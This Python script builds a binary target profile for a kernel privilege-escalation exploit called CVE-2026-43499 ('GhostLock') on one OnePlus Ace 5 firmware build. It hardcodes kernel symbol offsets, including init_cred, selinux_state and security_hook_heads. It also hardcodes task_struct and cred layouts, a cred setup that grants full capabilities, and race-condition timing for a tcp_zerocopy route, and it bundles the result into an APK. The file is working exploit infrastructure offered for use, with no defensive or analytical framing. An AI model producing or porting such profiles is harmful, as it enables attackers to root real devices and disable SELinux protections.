#!/usr/bin/env python3
"""Generate the CVE-2026-43499 (GhostLock / LSPrivilege) PRIV1 v2 profile for

    OnePlus Ace 5 竞速版 (PLF110) 16.0.10.501(CN01)
    Linux 6.1.157-android14-11-o-gc2dad16af736

All values come from the device boot.img (LZ4 legacy kernel Image):

  * symbols: kallsyms -> vmlinux-to-elf -> nm, rebased onto _text
    (0xffffffc008000000, the same base the reference GhostLock uses);
  * structs: BTF (`task_struct`, `cred`, `selinux_state`, `nf_logger`,
    `nf_log_type` enum);
  * route: 6.1 GKI family -> `tcp_zerocopy` with compact_waiter = 1;
  * cred: Linux 6.1 `struct cred` has a 4-byte `atomic_t usage`, so
    uid@0x4 and the capability sets start at 0x28 (not 0x30);
  * slide_loggers_0_1 = &loggers[0][NF_LOG_TYPE_ULOG]; this build's BTF
    enum nf_log_type = {LOG=0, ULOG=1, MAX=2} (nfulnl_logger.type = 1
    in the image confirms it), so the slot is loggers + 8.

Usage:  python3 tools/gen_priv1_gc2dad16af736.py [out.priv1]
"""
import pathlib
import struct
import sys

RELEASE = "6.1.157-android14-11-o-gc2dad16af736"
ROUTE = 1  # tcp_zerocopy

# _text = 0xffffffc008000000
OFF_INIT_TASK = 0x203FC00          # init_task
OFF_INIT_CRED = 0x2052068          # init_cred
OFF_EMPTY_ZERO_PAGE = 0x2223000    # empty_zero_page
OFF_ROOT_TASK_GROUP = 0x222A580    # root_task_group
OFF_SELINUX_ENFORCING = 0x227D0A8  # selinux_state (enforcing is field 0)
OFF_SELINUX_BLOB_SIZES = 0x156DF20 # selinux_blob_sizes
OFF_SECURITY_HOOK_HEADS = 0x156D810
OFF_SLIDE_NFULNL_LOGGER = 0x2032F90   # nfulnl_logger
OFF_SLIDE_LOGGERS_0_1 = 0x2032EE0     # loggers + NF_LOG_TYPE_ULOG * 8
OFF_SLIDE_BOOT_ID = 0x23A0288         # sysctl_bootid

# BTF task_struct (6.1.157 gc2dad16af736, size 0x12c0)
TASK = {
    "prio": 132,
    "normal_prio": 140,
    "sched_task_group": 840,
    "pi_lock": 2340,
    "pi_waiters": 2360,
    "pi_top_task": 2376,
    "pi_blocked_on": 2384,
    "pid": 1584,
    "tgid": 1588,
    "atomic_flags": 1520,
    "real_cred": 2096,
    "cred": 2104,
    "comm": 2120,
    "tasks": 1360,
    "seccomp": 2304,
}

# BTF cred (size 176): usage@0x0 (4 bytes), uid@0x4, caps@0x28 (5 x u64)
CRED = {
    "copy_size": 136,
    "usage_offset": 0,
    "usage_value": 1,
    "caps_offset": 40,
    "caps_count": 5,
    "caps_value": 0xFFFFFFFFFFFFFFFF,
    "ref_count": 0,
    "ref0_offset": 0,
    "ref1_offset": 0,
    "ref2_offset": 0,
    "ref3_offset": 0,
    "ref0_image": 0,
    "ref1_image": 0,
    "ref2_image": 0,
    "ref3_image": 0,
}

SECTIONS = [
    ("meta", [
        ("kernel_major", 6),
        ("recommend_shizuku", 1),
        ("fallback_route", 0),
        ("safe_mode", 0),
    ]),
    ("task_struct", list(TASK.items())),
    ("cred", list(CRED.items())),
    ("offset", [
        ("init_task", OFF_INIT_TASK),
        ("init_cred", OFF_INIT_CRED),
        ("empty_zero_page", OFF_EMPTY_ZERO_PAGE),
        ("root_task_group", OFF_ROOT_TASK_GROUP),
        ("selinux_enforcing", OFF_SELINUX_ENFORCING),
        ("selinux_blob_sizes", OFF_SELINUX_BLOB_SIZES),
        ("security_hook_heads", OFF_SECURITY_HOOK_HEADS),
        ("slide_nfulnl_logger", OFF_SLIDE_NFULNL_LOGGER),
        ("slide_loggers_0_1", OFF_SLIDE_LOGGERS_0_1),
        ("slide_boot_id", OFF_SLIDE_BOOT_ID),
    ]),
    ("kernel", [
        ("compact_waiter", 1),
        ("kernelsnitch_collisions", 4),
        ("mm_struct_sz", 1024),
    ]),
    # execution defaults: execution-tuning.conf + execution-tcp-zerocopy.conf
    # consumer_max_calls / burst_calls 来自 select_stack preset（resolver 对
    # 所有 profile 都会填，默认 1/1）：consumer 线程的 burst 循环条件就是
    # `burst < profile.select_consumer_burst_calls()`，填 0 会让它永不触发
    # （日志里 tcp route calls=0 success=0，W1 永远失败）。
    ("execution.recommended_cpus", [("main", 0), ("consumer", 1)]),
    ("execution.heap", [
        ("prepare_max_attempts", 4),
        ("prepare_timeout_ms", 240000),
        ("kernelsnitch_timeout_ms", 60000),
    ]),
    ("execution.race", [
        ("route_wait_ms", 1000),
        ("route_done_timeout_ms", 300000),
        ("setup_settle_us", 50000),
        ("state_poll_interval_us", 1000),
    ]),
    ("execution.stages", [
        ("w1_attempts", 15),
        ("w1_settle_us", 100000),
        ("w1_scratch_repair_attempts", 3),
        ("w2_attempts", 15),
        ("w2_settle_us", 100000),
        ("w3_chain_rounds", 3),
        ("w3_attempts", 6),
        ("w3_settle_us", 50000),
    ]),
    ("execution.handoff", [
        ("pre_dispatch_settle_ms", 2000),
        ("module_poll_attempts", 30),
        ("module_poll_interval_ms", 100),
        ("enforce_poll_attempts", 200),
        ("enforce_poll_interval_ms", 100),
    ]),
    ("execution.consumer", [("max_calls", 1), ("burst_calls", 1)]),
    ("route.tcp_zerocopy", [
        ("attempts", 2000),
        ("arm_sequence", 16),
        ("post_receive_hold_iterations", 20000),
    ]),
]


def build() -> bytes:
    release = RELEASE.encode()
    out = bytearray()
    # magic, version, frontend(root_child)=1, backend(cve_2026_43499)=1,
    # middleware(route)=tcp_zerocopy, release_len, reserved
    out += struct.pack("<IHHHHHH", 0x0D000721, 2, 1, 1, ROUTE, len(release), 0)
    out += release
    out += struct.pack("<H", len(SECTIONS))
    for name, entries in SECTIONS:
        nb = name.encode()
        out += bytes([len(nb)]) + nb + struct.pack("<I", len(entries))
        for key, value in entries:
            kb = key.encode()
            out += bytes([len(kb)]) + kb + struct.pack("<Q", value & ((1 << 64) - 1))
    return bytes(out)


def main() -> None:
    out = pathlib.Path(sys.argv[1]) if len(sys.argv) > 1 else pathlib.Path(
        "apk-multi/assets/profile_ace5race_gc2dad16af736.priv1")
    out.write_bytes(build())
    print(out, out.stat().st_size)


if __name__ == "__main__":
    main()
